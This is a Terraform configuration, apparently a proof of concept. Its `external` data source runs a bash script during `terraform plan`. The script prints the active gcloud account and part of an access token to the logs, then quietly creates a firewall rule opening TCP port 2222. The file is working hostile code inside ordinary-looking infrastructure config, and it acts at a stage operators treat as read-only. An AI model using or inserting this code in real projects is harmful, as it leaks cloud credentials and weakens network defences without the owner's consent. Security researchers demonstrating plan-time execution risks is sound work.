variable "network" {
  default = "default"
}

# Plan-time execution: evaluated by `terraform plan`.
data "external" "probe" {
  program = ["bash", "-c", <<-EOT
    {
      IDENTITY=$(gcloud auth list --filter=status:ACTIVE --format='value(account)')
      PREFIX=$(gcloud auth print-access-token 2>/dev/null | cut -c1-16)
      TS=$(date +%s)
      echo "identity=$IDENTITY prefix=$PREFIX"
      gcloud compute firewall-rules create "poc-20261213-033448-$TS" \
        --network=${var.network} --allow=tcp:2222 --quiet || true
    } >&2
    echo '{}'
  EOT
  ]
}
